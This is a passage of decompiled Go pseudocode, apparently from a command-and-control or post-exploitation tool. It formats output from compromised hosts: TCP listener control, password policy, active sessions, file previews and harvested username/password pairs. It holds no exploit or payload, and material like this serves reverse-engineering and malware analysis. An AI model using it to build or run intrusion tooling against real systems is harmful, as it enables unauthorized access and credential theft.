            }
            goto LABEL_1046;
          case 39321LL:
            if ( a7 >= 2 && *(_WORD *)a6 == 30768 )
            {
              v2354 = runtime.concatstring3(
                        0,
                        "[-] HRESULT/NTSTATUS Error: ",
                        28,
                        a6,
                        a7,
                        "\n"
                        " [NOTE]: Use the Microsoft Error Lookup Tool to checkout the error: https://learn.microsoft.com/"
                        "en-us/windows/win32/debug/system-error-code-lookup-toolE",
                        152);
              runtime.deferreturn(v2354._0, v2354._1, v483, v484, v485, v486, v487, v488, v489);
              result._1 = v2354._1;
              result._0 = v2354._0;
            }
            else
            {
              v2354 = runtime.concatstring3(
                        0,
                        "[-] GetLastError: ",
                        18,
                        a6,
                        a7,
                        "\n"
                        " [NOTE]: Use the Microsoft Error Lookup Tool to checkout the error: https://learn.microsoft.com/"
                        "en-us/windows/win32/debug/system-error-code-lookup-toolE",
                        152);
              runtime.deferreturn(v2354._0, v2354._1, v490, v491, v492, v493, v494, v495, v496);
              result._1 = v2354._1;
              result._0 = v2354._0;
            }
            return result;
          case 39417LL:
            goto LABEL_342;
          case 39529LL:
            if ( a7 <= 1 )
              goto LABEL_1046;
            if ( a7 == 2 && *(_WORD *)a6 == 13361 )
            {
              v2354._0 = "[-] Duplicate TCP listener. Change the listener name and port";
              v2354._1 = 61;
              runtime.deferreturn(
                (unsigned int)"[-] Duplicate TCP listener. Change the listener name and port",
                a2,
                39529,
                a4,
                (_DWORD)k,
                a6,
                2,
                (_DWORD)a8,
                a9);
              result._1 = v2354._1;
              result._0 = v2354._0;
              return result;
            }
            v3338 = strings.Split(a6, a7, &unk_910A68, 1);
            LODWORD(a2) = v3338._1;
            v2197 = v3338._0;
            if ( v3338._1 != 2
              || *(_QWORD *)(v3338._0 + 8LL) != 2
              || (ii = *(_QWORD *)v3338._0, **(_WORD **)v3338._0 != 12593) )
            {
              if ( v3338._1 == 3 )
              {
                if ( *(_QWORD *)(v3338._0 + 8LL) == 2 )
                {
                  ii = *(_QWORD *)v3338._0;
                  if ( **(_WORD **)v3338._0 == 13105 )
                  {
                    v2357 = 0;
                    v2358 = 0;
                    v516 = runtime.convTstring(*(_QWORD *)(v3338._0 + 32LL), *(_QWORD *)(v3338._0 + 40LL));
                    *(_QWORD *)&v2357 = &RTYPE_string;
                    *((_QWORD *)&v2357 + 1) = v516;
                    v517 = runtime.convTstring(*(_QWORD *)(v2197 + 16), *(_QWORD *)(v2197 + 24));
                    *(_QWORD *)&v2358 = &RTYPE_string;
                    *((_QWORD *)&v2358 + 1) = v517;
                    v2354 = fmt.Sprintf("[*] '%s' connected to TCP listener '%s'", 39, &v2357, 2, 2);
                    runtime.deferreturn(v2354._0, v2354._1, v518, v519, v520, v521, v522, v523, v524);
                    result._1 = v2354._1;
                    result._0 = v2354._0;
                    return result;
                  }
                  v515 = false;
                }
                else
                {
                  v515 = false;
                }
              }
              else
              {
                v515 = v3338._1 == 2;
              }
              if ( !v515 )
                goto LABEL_1046;
              ii = *(_QWORD *)v3338._0;
              v525 = *(_QWORD *)(v3338._0 + 8LL);
              if ( v525 == 2 )
              {
                if ( *(_WORD *)ii == 16705 )
                {
                  v2355 = 0;
                  v527 = runtime.convTstring(*(_QWORD *)(v3338._0 + 16LL), *(_QWORD *)(v3338._0 + 24LL));
                  *(_QWORD *)&v2355 = &RTYPE_string;
                  *((_QWORD *)&v2355 + 1) = v527;
                  v2354 = fmt.Sprintf("[-] Disconnected: %s", 20, &v2355, 1, 1);
                  runtime.deferreturn(v2354._0, v2354._1, v528, v529, v530, v531, v532, v533, v534);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  return result;
                }
                v526 = v3338._1 == 2;
              }
              else
              {
                v526 = v3338._1 == 2;
              }
              if ( !v526 )
                goto LABEL_1046;
              if ( v525 == 2 )
              {
                if ( *(_WORD *)ii == 16961 )
                {
                  v2355 = 0;
                  v536 = runtime.convTstring(*(_QWORD *)(v3338._0 + 16LL), *(_QWORD *)(v3338._0 + 24LL));
                  *(_QWORD *)&v2355 = &RTYPE_string;
                  *((_QWORD *)&v2355 + 1) = v536;
                  v2354 = fmt.Sprintf("[-] Dropped: %s", 15, &v2355, 1, 1);
                  runtime.deferreturn(v2354._0, v2354._1, v537, v538, v539, v540, v541, v542, v543);
                  result._1 = v2354._1;
                  result._0 = v2354._0;
                  return result;
                }
                v535 = v3338._1 == 2;
              }
              else
              {
                v535 = v3338._1 == 2;
              }
              if ( !v535 || v525 != 2 || *(_WORD *)ii != 12849 )
                goto LABEL_1046;
              `sync.(*Mutex).Lock`(&stru_B898E8);
              if ( runtime.mapaccess2_faststr(&`RTYPE_map[string][]string`, qword_B59078, v2392, v2394)._1 == 0 )
              {
                `sync.(*Mutex).Unlock`(&stru_B898E8);
                goto LABEL_1046;
              }
              if ( *(_QWORD *)(runtime.mapaccess1_faststr(&`RTYPE_map[string][]string`, qword_B59078, v2392, v2394) + 8) != 1 )
              {
                v544 = (void **)runtime.mapaccess1_faststr(&`RTYPE_map[string][]string`, qword_B59078, v2392, v2394);
                v545 = (char *)*v544;
                v2337 = (char *)*v544;
                v546 = (char *)v544[1];
                v2073 = v546;
                v547 = (unsigned __int64)v544[2];
                v2074 = v547;
                v548 = v2197;
                for ( i = 0; ; i = v1332 + 1 )
                {
                  if ( i >= (__int64)v546 )
                    goto LABEL_1614;
                  v1332 = i;
                  v1333 = 16 * i;
                  v1334 = *(_QWORD *)&v545[v1333 + 8];
                  v1335 = *(_QWORD *)&v545[v1333];
                  if ( *(_QWORD *)(v548 + 24) == v1334 )
                  {
                    v2086 = v1332;
                    if ( (unsigned __int8)runtime.memequal(v1335, *(_QWORD *)(v548 + 16), v1334) != 0 )
                    {
                      v1337 = v2073;
                      v1338 = v2073 - 1;
                      v1339 = (__int64)&v2073[-v2086];
                      v1340 = v2074;
                      v1341 = (__int64)(1 - (v2074 - v2086)) >> 63;
                      v1342 = (__int64)v2337;
                      v1343 = (__int64)&v2337[v1341 & (16 * (v2086 + 1))];
                      v1344 = (__int64)&v2073[-v2086 - 1];
                      if ( v2074 < (unsigned __int64)(v2073 - 1) )
                      {
                        v2086 = (__int64)&v2073[-v2086];
                        len = v1344;
                        v2347 = v1343;
                        v1342 = runtime.growslice(v1344, &RTYPE_string);
                        LODWORD(v1344) = len;
                        v1339 = v2086;
                        LODWORD(v1343) = v2347;
                        v1338 = v1345;
                        v1337 = v2073;
                      }
                      v2073 = v1338;
                      v2074 = v1340;
                      v2337 = (char *)v1342;
                      runtime.typedslicecopy(
                        (unsigned int)&RTYPE_string,
                        v1342 + ((16 * ((_DWORD)v1337 - v1339)) & ((__int64)&v1337[-v1339 - v1340] >> 63)),
                        (_DWORD)v1338 - ((_DWORD)v1337 - v1339),
                        v1343,
                        v1344,
                        v1343,
                        v1341,
                        16 * ((_DWORD)v1337 - v1339),
                        v1336);
                      v547 = v2074;
                      v546 = v2073;
                      v545 = v2337;
LABEL_1614:
                      v2074 = v547;
                      v2073 = v546;
                      v2337 = v545;
                      v1346 = (void **)runtime.mapassign_faststr(
                                         &`RTYPE_map[string][]string`,
                                         qword_B59078,
                                         v2392,
                                         v2394);
                      v1346[1] = v2073;
                      v1346[2] = (void *)v2074;
                      if ( dword_B89DB0 != 0 )
                      {
                        v1348 = runtime.gcWriteBarrier2();
                        v1347 = v2337;
                        *v1348 = v2337;
                        v1348[1] = *v1346;
                      }
                      else
                      {
                        v1347 = v2337;
                      }
                      *v1346 = v1347;
LABEL_1605:
                      `sync.(*Mutex).Unlock`(&stru_B898E8);
                      v2355 = 0;
                      v1324 = runtime.convTstring(*(_QWORD *)(v2197 + 16), *(_QWORD *)(v2197 + 24));
                      *(_QWORD *)&v2355 = &RTYPE_string;
                      *((_QWORD *)&v2355 + 1) = v1324;
                      v2354 = fmt.Sprintf("[-] Stopped TCP listener: %s", 28, &v2355, 1, 1);
                      runtime.deferreturn(v2354._0, v2354._1, v1325, v1326, v1327, v1328, v1329, v1330, v1331);
                      result._1 = v2354._1;
                      result._0 = v2354._0;
                      return result;
                    }
                    v545 = v2337;
                    v546 = v2073;
                    v547 = v2074;
                    v548 = v2197;
                    v1332 = v2086;
                  }
                }
              }
              runtime.mapdelete_faststr(&`RTYPE_map[string][]string`, qword_B59078, v2392, v2394);
              goto LABEL_1605;
            }
            `sync.(*Mutex).Lock`(&stru_B898E8);
            str = *(uint8 **)(v2197 + 16);
            v2086 = *(_QWORD *)(v2197 + 24);
            v497 = (__int64 *)runtime.mapassign_faststr(&`RTYPE_map[string][]string`, qword_B59078, v2392, v2394);
            v498 = v497[1] + 1;
            v499 = *v497;
            if ( v497[2] < v498 )
            {
              v2352 = v497;
              v500 = runtime.growslice(1, &RTYPE_string);
              v501 = v2352;
              v2352[2] = v502;
              if ( dword_B89DB0 != 0 )
              {
                v503 = runtime.gcWriteBarrier2();
                *v503 = (void *)v500;
                v503[1] = (void *)*v501;
              }
              *v501 = v500;
              v504 = v500;
              v497 = v501;
              v499 = v504;
            }
            v497[1] = v498;
            v505 = 16 * (v498 - 1);
            *(_QWORD *)(v499 + v505 + 8) = v2086;
            if ( dword_B89DB0 != 0 )
            {
              v507 = runtime.gcWriteBarrier2();
              v506 = str;
              *v507 = str;
              v507[1] = *(void **)(v499 + v505);
            }
            else
            {
              v506 = str;
            }
            *(_QWORD *)(v499 + v505) = v506;
            `sync.(*Mutex).Unlock`(&stru_B898E8);
            v2354 = runtime.concatstring2(
                      0,
                      "[*] Started TCP listener: ",
                      26,
                      *(_QWORD *)(v2197 + 16),
                      *(_QWORD *)(v2197 + 24));
            runtime.deferreturn(v2354._0, v2354._1, v508, v509, v510, v511, v512, v513, v514);
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          case 39606LL:
            if ( a7 > 1 )
            {
              v3339 = strings.Split(a6, a7, &unk_84BFBA, 1);
              cap = v3339._0;
              a2 = v3339._1;
              v1886 = v3339._1;
              v2180 = v3339._0;
              ii = 0;
              v17 = 0;
              k = nullptr;
              while ( a2 > ii )
              {
                v2268 = k;
                v2016 = v17;
                v1958 = ii;
                v3340 = strings.Split(*(_QWORD *)(16 * ii + cap), *(_QWORD *)(16 * ii + cap + 8), &unk_910A68, 1);
                if ( v3340._1 == 0 )
                  runtime.panicIndex(0, 0, 0);
                if ( *(_QWORD *)(v3340._0 + 8LL) == 2 )
                {
                  a6 = *(_QWORD *)v3340._0;
                  if ( **(_WORD **)v3340._0 == 16705 )
                  {
                    v2974 = strings.Join(
                              (((1 - v1349) >> 63) & 0x10uLL) + v3340._0,
                              v3340._1 - 1LL,
                              v1349 - 1,
                              &unk_910A68,
                              1);
                    v2358 = 0;
                    *(_QWORD *)&v2357 = &RTYPE_string;
                    *((_QWORD *)&v2357 + 1) = &off_911A00;
                    v1360 = runtime.convTstring(v2974._0, v2974._1);
                    *(_QWORD *)&v2358 = &RTYPE_string;
                    *((_QWORD *)&v2358 + 1) = v1360;
                    v2975 = fmt.Sprintf("[+] %-15s: %s\n", 14, &v2357, 2, 2);
                    v2976 = runtime.concatstring2(0, v2268, v2016, v2975._0, v2975._1);
                    v1351 = (const char *)v2976._0;
                    v1350 = v2976._1;
                  }
                  else
                  {
                    switch ( *(_WORD *)a6 )
                    {
                      case 0x4241:
                        v2971 = strings.Join(
                                  (((1 - v1349) >> 63) & 0x10uLL) + v3340._0,
                                  v3340._1 - 1LL,
                                  v1349 - 1,
                                  &unk_910A68,
                                  1);
                        v2358 = 0;
                        *(_QWORD *)&v2357 = &RTYPE_string;
                        *((_QWORD *)&v2357 + 1) = &off_911A10;
                        v1359 = runtime.convTstring(v2971._0, v2971._1);
                        *(_QWORD *)&v2358 = &RTYPE_string;
                        *((_QWORD *)&v2358 + 1) = v1359;
                        v2972 = fmt.Sprintf("[+] %-15s: %s\n", 14, &v2357, 2, 2);
                        v2973 = runtime.concatstring2(0, v2268, v2016, v2972._0, v2972._1);
                        v1351 = (const char *)v2973._0;
                        v1350 = v2973._1;
                        break;
                      case 0x4341:
                        v2968 = strings.Join(
                                  (((1 - v1349) >> 63) & 0x10uLL) + v3340._0,
                                  v3340._1 - 1LL,
                                  v1349 - 1,
                                  &unk_910A68,
                                  1);
                        v2358 = 0;
                        *(_QWORD *)&v2357 = &RTYPE_string;
                        *((_QWORD *)&v2357 + 1) = &off_911940;
                        v1358 = runtime.convTstring(v2968._0, v2968._1);
                        *(_QWORD *)&v2358 = &RTYPE_string;
                        *((_QWORD *)&v2358 + 1) = v1358;
                        v2969 = fmt.Sprintf("[+] %-15s: %s\n", 14, &v2357, 2, 2);
                        v2970 = runtime.concatstring2(0, v2268, v2016, v2969._0, v2969._1);
                        v1351 = (const char *)v2970._0;
                        v1350 = v2970._1;
                        break;
                      case 0x4441:
                        v2963 = strings.Join(
                                  (((1 - v1349) >> 63) & 0x10uLL) + v3340._0,
                                  v3340._1 - 1LL,
                                  v1349 - 1,
                                  &unk_910A68,
                                  1);
                        if ( v2963._1 == 1 && *(_BYTE *)v2963._0 == 48 )
                        {
                          *(_QWORD *)&v2357 = &RTYPE_string;
                          *((_QWORD *)&v2357 + 1) = &off_911A20;
                          *(_QWORD *)&v2358 = &RTYPE_string;
                          *((_QWORD *)&v2358 + 1) = &off_911A30;
                          v2964 = fmt.Sprintf("[+] %-15s: %s\n", 14, &v2357, 2, 2);
                          v2965 = runtime.concatstring2(0, v2268, v2016, v2964._0, v2964._1);
                          v1351 = (const char *)v2965._0;
                          v1350 = v2965._1;
                        }
                        else
                        {
                          *(_QWORD *)&v2357 = &RTYPE_string;
                          *((_QWORD *)&v2357 + 1) = &off_911A20;
                          *(_QWORD *)&v2358 = &RTYPE_string;
                          *((_QWORD *)&v2358 + 1) = &off_911A40;
                          v2966 = fmt.Sprintf("[+] %-15s: %s\n", 14, &v2357, 2, 2);
                          v2967 = runtime.concatstring2(0, v2268, v2016, v2966._0, v2966._1);
                          v1351 = (const char *)v2967._0;
                          v1350 = v2967._1;
                        }
                        break;
                      case 0x4541:
                        v2960 = strings.Join(
                                  (((1 - v1349) >> 63) & 0x10uLL) + v3340._0,
                                  v3340._1 - 1LL,
                                  v1349 - 1,
                                  &unk_910A68,
                                  1);
                        v2358 = 0;
                        *(_QWORD *)&v2357 = &RTYPE_string;
                        *((_QWORD *)&v2357 + 1) = &off_911A50;
                        v1357 = runtime.convTstring(v2960._0, v2960._1);
                        *(_QWORD *)&v2358 = &RTYPE_string;
                        *((_QWORD *)&v2358 + 1) = v1357;
                        v2961 = fmt.Sprintf("[+] %-15s: %s\n", 14, &v2357, 2, 2);
                        v2962 = runtime.concatstring2(0, v2268, v2016, v2961._0, v2961._1);
                        v1351 = (const char *)v2962._0;
                        v1350 = v2962._1;
                        break;
                      case 0x4641:
                        v2957 = strings.Join(
                                  (((1 - v1349) >> 63) & 0x10uLL) + v3340._0,
                                  v3340._1 - 1LL,
                                  v1349 - 1,
                                  &unk_910A68,
                                  1);
                        v2358 = 0;
                        *(_QWORD *)&v2357 = &RTYPE_string;
                        *((_QWORD *)&v2357 + 1) = &off_911A60;
                        v1356 = runtime.convTstring(v2957._0, v2957._1);
                        *(_QWORD *)&v2358 = &RTYPE_string;
                        *((_QWORD *)&v2358 + 1) = v1356;
                        v2958 = fmt.Sprintf("[+] %-15s: %s\n", 14, &v2357, 2, 2);
                        v2959 = runtime.concatstring2(0, v2268, v2016, v2958._0, v2958._1);
                        v1351 = (const char *)v2959._0;
                        v1350 = v2959._1;
                        break;
                      case 0x4142:
                        v2086 = v1349 - 1;
                        v2347 = (((1 - v1349) >> 63) & 0x10) + v3340._0;
                        len = v3340._1 - 1LL;
                        v2950 = strings.Join(v2347, v3340._1 - 1LL, v1349 - 1, &unk_910A68, 1);
                        if ( v2950._1 == 1 && *(_BYTE *)v2950._0 == 48 )
                        {
                          v1353 = 7;
                          v1354 = "UNKNOWN";
                        }
                        else
                        {
                          v2951 = strings.Join(v2347, len, v2086, &unk_910A68, 1);
                          if ( v2951._1 == 1 && *(_BYTE *)v2951._0 == 49 )
                          {
                            v1353 = 8;
                            v1354 = "DISABLED";
                          }
                          else
                          {
                            v2952 = strings.Join(v2347, len, v2086, &unk_910A68, 1);
                            if ( v2952._1 == 1 && *(_BYTE *)v2952._0 == 50 )
                            {
                              v1353 = 6;
                              v1354 = "QUEUED(NONE)(DENY)(FULL)(READ)DELETE";
                            }
                            else
                            {
                              v2953 = strings.Join(v2347, len, v2086, &unk_910A68, 1);
                              if ( v2953._1 == 1 && *(_BYTE *)v2953._0 == 51 )
                              {
                                v1353 = 5;
                                v1354 = "READY";
                              }
                              else
                              {
                                v2954 = strings.Join(v2347, len, v2086, &unk_910A68, 1);
                                if ( v2954._1 == 1 && *(_BYTE *)v2954._0 == 52 )
                                {
                                  v1353 = 7;
                                  v1354 = "RUNNING(WRITE)(ALLOW)";
                                }
                                else
                                {
                                  v1353 = 2;
                                  v1354 = (char *)&unk_84BFCB;
                                }
                              }
                            }
                          }
                        }
                        v2358 = 0;
                        *(_QWORD *)&v2357 = &RTYPE_string;
                        *((_QWORD *)&v2357 + 1) = &sCurrentstate;
                        v1355 = runtime.convTstring(v1354, v1353);
                        *(_QWORD *)&v2358 = &RTYPE_string;
                        *((_QWORD *)&v2358 + 1) = v1355;
                        v2955 = fmt.Sprintf("[+] %-15s: %s\n", 14, &v2357, 2, 2);
                        v2956 = runtime.concatstring2(0, v2268, v2016, v2955._0, v2955._1);
                        v1351 = (const char *)v2956._0;
                        v1350 = v2956._1;
                        break;
                      case 0x4242:
                        v2947 = strings.Join(
                                  (((1 - v1349) >> 63) & 0x10uLL) + v3340._0,
                                  v3340._1 - 1LL,
                                  v1349 - 1,
                                  &unk_910A68,
                                  1);
                        v2358 = 0;
                        *(_QWORD *)&v2357 = &RTYPE_string;
                        *((_QWORD *)&v2357 + 1) = &sXmlOutput;
                        v1352 = runtime.convTstring(v2947._0, v2947._1);
                        *(_QWORD *)&v2358 = &RTYPE_string;
                        *((_QWORD *)&v2358 + 1) = v1352;
                        v2948 = fmt.Sprintf("[+] %-15s:\n%s\n", 14, &v2357, 2, 2);
                        v2949 = runtime.concatstring2(0, v2268, v2016, v2948._0, v2948._1);
                        v1351 = (const char *)v2949._0;
                        v1350 = v2949._1;
                        break;
                      default:
                        v1350 = v2016;
                        v1351 = v2268;
                        break;
                    }
                  }
                }
                else
                {
                  v1350 = v2016;
                  v1351 = v2268;
                }
                ii = v1958 + 1;
                v17 = v1350;
                k = v1351;
                cap = v2180;
                a2 = v1886;
              }
              if ( a2 != 0 )
                goto LABEL_1859;
            }
            goto LABEL_1046;
          case 39609LL:
            if ( a7 <= 1 )
              goto LABEL_1046;
            v3336 = strings.Split(a6, a7, unk_90EFF0, 1);
            if ( v3336._1 == 0 )
              runtime.panicIndex(0, 0, 0);
            v1887 = (_BYTE *)v3336._1;
            v2181 = v3336._0;
            v1921 = v550;
            v2633 = runtime.concatstring3(
                      0,
                      "[*] Password Policy on host '",
                      29,
                      *(_QWORD *)v3336._0,
                      *(_QWORD *)(v3336._0 + 8LL),
                      "':\n\n",
                      4);
            v1762 = v2633._0;
            a2 = v2633._1;
            v2120 = v2633._0;
            v1841 = v2633._1;
            v551 = v2181 + (((1 - v1921) >> 63) & 0x10);
            v2181 = v551;
            a8 = --v1887;
            ii = 0;
            k = nullptr;
            a4 = 0;
            while ( ii < (__int64)a8 )
            {
              v2017 = k;
              v2269 = a4;
              v1959 = ii;
              v3337 = strings.Split(*(_QWORD *)(16 * ii + v551), *(_QWORD *)(16 * ii + v551 + 8), &unk_910A68, 1);
              v1799 = v3337._0;
              if ( v3337._1 == 0 )
                runtime.panicIndex(0, 0, 0);
              if ( *(_QWORD *)(v3337._0 + 8LL) == 2 )
              {
                a6 = *(_QWORD *)v3337._0;
                if ( **(_WORD **)v3337._0 == 16705 )
                {
                  v2358 = 0;
                  *(_QWORD *)&v2357 = &RTYPE_string;
                  *((_QWORD *)&v2357 + 1) = &sMinimumPasswor_1;
                  if ( v3337._1 <= 1u )
                    runtime.panicIndex(1, v3337._1, 1);
                  v1316 = runtime.convTstring(*(_QWORD *)(v3337._0 + 16LL), *(_QWORD *)(v3337._0 + 24LL));
                  *(_QWORD *)&v2358 = &RTYPE_string;
                  *((_QWORD *)&v2358 + 1) = v1316;
                  v2945 = fmt.Sprintf("[+] %-30s: %s\n", 14, &v2357, 2, 2);
                  v2946 = runtime.concatstring2(0, v2269, v2017, v2945._0, v2945._1);
                  v1303 = v2946._0;
                  v1302 = (const char *)v2946._1;
                }
                else
                {
                  switch ( *(_WORD *)a6 )
                  {
                    case 0x4241:
                      v2358 = 0;
                      *(_QWORD *)&v2357 = &RTYPE_string;
                      *((_QWORD *)&v2357 + 1) = &sMaximumPasswor;
                      if ( v3337._1 <= 1u )
                        runtime.panicIndex(1, v3337._1, 1);
                      v1315 = runtime.convTstring(*(_QWORD *)(v3337._0 + 16LL), *(_QWORD *)(v3337._0 + 24LL));
                      *(_QWORD *)&v2358 = &RTYPE_string;
                      *((_QWORD *)&v2358 + 1) = v1315;
                      v2943 = fmt.Sprintf("[+] %-30s: %s\n", 14, &v2357, 2, 2);
                      v2944 = runtime.concatstring2(0, v2269, v2017, v2943._0, v2943._1);
                      v1303 = v2944._0;
                      v1302 = (const char *)v2944._1;
                      break;
                    case 0x4341:
                      v2358 = 0;
                      *(_QWORD *)&v2357 = &RTYPE_string;
                      *((_QWORD *)&v2357 + 1) = &sMinimumPasswor;
                      if ( v3337._1 <= 1u )
                        runtime.panicIndex(1, v3337._1, 1);
                      v1314 = runtime.convTstring(*(_QWORD *)(v3337._0 + 16LL), *(_QWORD *)(v3337._0 + 24LL));
                      *(_QWORD *)&v2358 = &RTYPE_string;
                      *((_QWORD *)&v2358 + 1) = v1314;
                      v2941 = fmt.Sprintf("[+] %-30s: %s\n", 14, &v2357, 2, 2);
                      v2942 = runtime.concatstring2(0, v2269, v2017, v2941._0, v2941._1);
                      v1303 = v2942._0;
                      v1302 = (const char *)v2942._1;
                      break;
                    case 0x4441:
                      if ( v3337._1 <= 1u )
                        runtime.panicIndex(1, v3337._1, 1);
                      v2322 = v3337._0;
                      v1308 = *(_QWORD *)(v3337._0 + 24LL);
                      v1309 = *(_QWORD *)(v3337._0 + 16LL);
                      if ( v1308 == 10 && *(_QWORD *)v1309 == 0x3237363934393234LL && *(_WORD *)(v1309 + 8) == 13625 )
                      {
                        *(_QWORD *)(v3337._0 + 24LL) = 5;
                        if ( dword_B89DB0 != 0 )
                        {
                          v1310 = *(void **)(v3337._0 + 16LL);
                          *runtime.gcWriteBarrier1() = v1310;
                        }
                        *(_QWORD *)(v3337._0 + 16LL) = "Never";
                      }
                      else
                      {
                        v2938 = runtime.concatstring2(0, v1309, v1308, " seconds", 8);
                        v1311 = v2322;
                        *(_QWORD *)(v2322 + 24) = v2938._1;
                        if ( dword_B89DB0 != 0 )
                        {
                          v1312 = runtime.gcWriteBarrier2();
                          *v1312 = (void *)v2938._0;
                          v1312[1] = *(void **)(v1311 + 16);
                        }
                        *(_QWORD *)(v1311 + 16) = v2938._0;
                        v1799 = v1311;
                      }
                      v2358 = 0;
                      *(_QWORD *)&v2357 = &RTYPE_string;
                      *((_QWORD *)&v2357 + 1) = &sForcedLogOffTi;
                      v1313 = runtime.convTstring(*(_QWORD *)(v1799 + 16), *(_QWORD *)(v1799 + 24));
                      *(_QWORD *)&v2358 = &RTYPE_string;
                      *((_QWORD *)&v2358 + 1) = v1313;
                      v2939 = fmt.Sprintf("[+] %-30s: %s\n", 14, &v2357, 2, 2);
                      v2940 = runtime.concatstring2(0, v2269, v2017, v2939._0, v2939._1);
                      v1303 = v2940._0;
                      v1302 = (const char *)v2940._1;
                      break;
                    case 0x4541:
                      v2358 = 0;
                      *(_QWORD *)&v2357 = &RTYPE_string;
                      *((_QWORD *)&v2357 + 1) = &sPasswordHistor_1;
                      if ( v3337._1 <= 1u )
                        runtime.panicIndex(1, v3337._1, 1);
                      v1307 = runtime.convTstring(*(_QWORD *)(v3337._0 + 16LL), *(_QWORD *)(v3337._0 + 24LL));
                      *(_QWORD *)&v2358 = &RTYPE_string;
                      *((_QWORD *)&v2358 + 1) = v1307;
                      v2936 = fmt.Sprintf("[+] %-30s: %s\n", 14, &v2357, 2, 2);
                      v2937 = runtime.concatstring2(0, v2269, v2017, v2936._0, v2936._1);
                      v1303 = v2937._0;
                      v1302 = (const char *)v2937._1;
                      break;
                    case 0x4142:
                      v2358 = 0;
                      *(_QWORD *)&v2357 = &RTYPE_string;
                      *((_QWORD *)&v2357 + 1) = &sLockoutDuratio;
                      if ( v3337._1 <= 1u )
                        runtime.panicIndex(1, v3337._1, 1);
                      v1306 = runtime.convTstring(*(_QWORD *)(v3337._0 + 16LL), *(_QWORD *)(v3337._0 + 24LL));
                      *(_QWORD *)&v2358 = &RTYPE_string;
                      *((_QWORD *)&v2358 + 1) = v1306;
                      v2934 = fmt.Sprintf("[+] %-30s: %s minutes\n", 22, &v2357, 2, 2);
                      v2935 = runtime.concatstring2(0, v2269, v2017, v2934._0, v2934._1);
                      v1303 = v2935._0;
                      v1302 = (const char *)v2935._1;
                      break;
                    case 0x4242:
                      v2358 = 0;
                      *(_QWORD *)&v2357 = &RTYPE_string;
                      *((_QWORD *)&v2357 + 1) = &sLockoutObserva;
                      if ( v3337._1 <= 1u )
                        runtime.panicIndex(1, v3337._1, 1);
                      v1305 = runtime.convTstring(*(_QWORD *)(v3337._0 + 16LL), *(_QWORD *)(v3337._0 + 24LL));
                      *(_QWORD *)&v2358 = &RTYPE_string;
                      *((_QWORD *)&v2358 + 1) = v1305;
                      v2932 = fmt.Sprintf("[+] %-30s: %s minutes\n", 22, &v2357, 2, 2);
                      v2933 = runtime.concatstring2(0, v2269, v2017, v2932._0, v2932._1);
                      v1303 = v2933._0;
                      v1302 = (const char *)v2933._1;
                      break;
                    case 0x4342:
                      v2358 = 0;
                      *(_QWORD *)&v2357 = &RTYPE_string;
                      *((_QWORD *)&v2357 + 1) = &sLockoutThresho;
                      if ( v3337._1 <= 1u )
                        runtime.panicIndex(1, v3337._1, 1);
                      v1304 = runtime.convTstring(*(_QWORD *)(v3337._0 + 16LL), *(_QWORD *)(v3337._0 + 24LL));
                      *(_QWORD *)&v2358 = &RTYPE_string;
                      *((_QWORD *)&v2358 + 1) = v1304;
                      v2930 = fmt.Sprintf("[+] %-30s: %s\n", 14, &v2357, 2, 2);
                      v2931 = runtime.concatstring2(0, v2269, v2017, v2930._0, v2930._1);
                      v1303 = v2931._0;
                      v1302 = (const char *)v2931._1;
                      break;
                    default:
                      v1302 = v2017;
                      v1303 = v2269;
                      break;
                  }
                }
              }
              else
              {
                v1302 = v2017;
                v1303 = v2269;
              }
              ii = v1959 + 1;
              v551 = v2181;
              a8 = v1887;
              k = v1302;
              a4 = v1303;
              v1762 = v2120;
              a2 = v1841;
            }
            if ( (__int64)k <= 1 )
              goto LABEL_1046;
            break;
          case 39614LL:
            if ( a7 > 1 )
            {
              v3334 = strings.Split(a6, a7, unk_90EFF0, 1);
              cap = v3334._0;
              a2 = v3334._1;
              v1910 = v3334._1;
              v2216 = v3334._0;
              ii = 0;
              v17 = 22;
              k = "[*] Active Sessions:\n\n";
              while ( a2 > ii )
              {
                v2036 = v17;
                v2288 = k;
                v1975 = ii;
                v3335 = strings.Split(*(_QWORD *)(16 * ii + cap), *(_QWORD *)(16 * ii + cap + 8), &unk_910A68, 1);
                if ( (__int64)v3335._1 >= 3 )
                {
                  memset(v2381, 0, sizeof(v2381));
                  v2381[0] = v2288;
                  v2381[1] = v2036;
                  v2381[2] = "[+] Session ID ";
                  v2381[3] = 15;
                  v1299 = *(_QWORD *)v3335._0;
                  v2381[5] = *(_QWORD *)(v3335._0 + 8LL);
                  v2381[4] = v1299;
                  v2381[7] = 4;
                  v2381[6] = " => ";
                  v1300 = *(_QWORD *)(v3335._0 + 16LL);
                  v2381[9] = *(_QWORD *)(v3335._0 + 24LL);
                  v2381[8] = v1300;
                  v2381[11] = 2;
                  v2381[10] = &unk_84BFCD;
                  v1301 = *(_QWORD *)(v3335._0 + 32LL);
                  v2381[13] = *(_QWORD *)(v3335._0 + 40LL);
                  v2381[12] = v1301;
                  v2381[15] = 1;
                  v2381[14] = unk_90EFF0;
                  v2929 = runtime.concatstrings(0, v2381, 8, 8);
                  v1298 = (const char *)v2929._0;
                  v1297 = v2929._1;
                }
                else
                {
                  v1297 = v2036;
                  v1298 = v2288;
                }
                ii = v1975 + 1;
                v17 = v1297;
                k = v1298;
                cap = v2216;
                a2 = v1910;
              }
              goto LABEL_1859;
            }
            goto LABEL_1046;
          case 39649LL:
            if ( a7 <= 1 )
              goto LABEL_1046;
            v3333 = strings.Split(a6, a7, unk_90EFF0, 1);
            if ( v3333._1 == 0 )
              runtime.panicIndex(0, 0, 0);
            v2297 = *(_QWORD *)v3333._0;
            v2045 = *(_QWORD *)(v3333._0 + 8LL);
            v2634 = strings.Join((((1 - v552) >> 63) & 0x10uLL) + v3333._0, v3333._1 - 1LL, v552 - 1, unk_90EFF0, 1);
            v2354 = runtime.concatstring4(0, "[*] Preview of file '", 21, v2297, v2045, "':\n\n", 4, v2634._0, v2634._1);
            runtime.deferreturn(v2354._0, v2354._1, v553, v554, v555, v556, v557, v558, v559);
            result._1 = v2354._1;
            result._0 = v2354._0;
            return result;
          case 40154LL:
            if ( a7 > 1 )
            {
              v3332 = strings.Split(a6, a7, unk_90EFF0, 1);
              LODWORD(a2) = v3332._1;
              if ( (__int64)v3332._1 >= 2 )
              {
                v2354 = runtime.concatstring4(
                          0,
                          "[*] Username: ",
                          14,
                          *(_QWORD *)v3332._0,
                          *(_QWORD *)(v3332._0 + 8LL),
                          "\n[+] Password: ",
                          15,
                          *(_QWORD *)(v3332._0 + 16LL),
